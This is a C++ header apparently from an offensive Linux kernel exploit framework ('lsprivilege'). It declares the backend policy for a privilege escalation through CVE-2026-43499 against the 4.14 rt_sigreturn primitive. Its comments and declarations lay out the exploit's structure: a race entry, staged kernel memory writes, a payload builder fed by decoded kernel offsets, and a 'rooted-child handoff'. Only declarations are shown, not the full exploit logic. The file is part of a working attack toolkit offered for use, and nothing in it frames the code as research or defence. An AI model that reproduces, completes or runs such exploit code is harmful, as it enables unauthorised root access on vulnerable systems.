#ifndef LSPRIVILEGE_CVE2026_43499_SIGRETURN_BACKEND_HPP
#define LSPRIVILEGE_CVE2026_43499_SIGRETURN_BACKEND_HPP

#include "memory/payload_builder.h"
#include "profile/model.h"
#include "route/backend_policy.hpp"
#include "route/component_catalog.hpp"
#include "session/exploit_session.hpp"
#include "session/stage_types.hpp"
#include "support/status.hpp"

namespace lsprivilege::session::backend {
    /* CVE-2026-43499 on the 4.14 rt_sigreturn primitive. The vregs overlay and
     * the configfs channel live in the sigreturn_stack middleware; this
     * backend keeps the W1/W2/W3 stage contract and the rooted-child handoff.
     *
     * The backend owns the race entry for its middleware: attack_write calls
     * the middleware's custom waiter directly so the generic waiter_thread
     * stays unchanged (cmp_disasm). */
    struct Cve2026_43499SigreturnPolicy final {
        static constexpr runtime::BackendKind kind =
                runtime::BackendKind::Cve2026_43499_Sigreturn;

        template <class Middleware>
        [[nodiscard]] static StageResult run(ExploitSession &session,
                                             const profile::kernel_offsets &decoded,
                                             const char *debug_dir, bool force_attack,
                                             VictimChain &chain);

        /* One stage write through the sigreturn middleware. Public for the
         * shape gate and for shared retry wrappers. */
        template <class Middleware>
        [[nodiscard]] static Status attack_write(ExploitSession &session,
                                                 const memory::WriteRequest &request,
                                                 const char *desc);

        /* Stage: process setup and profile installation. */
        [[nodiscard]] static StageResult run_setup(ExploitSession &session,
                                                   const profile::kernel_offsets &decoded,
                                                   const char *debug_dir, bool force_attack);
    };

    static_assert(Cve2026_43499SigreturnPolicy::kind ==
                  runtime::backend::Cve2026_43499Sigreturn::kind);
    static_assert(runtime::backend_available(Cve2026_43499SigreturnPolicy::kind));
} // namespace lsprivilege::session::backend

#endif
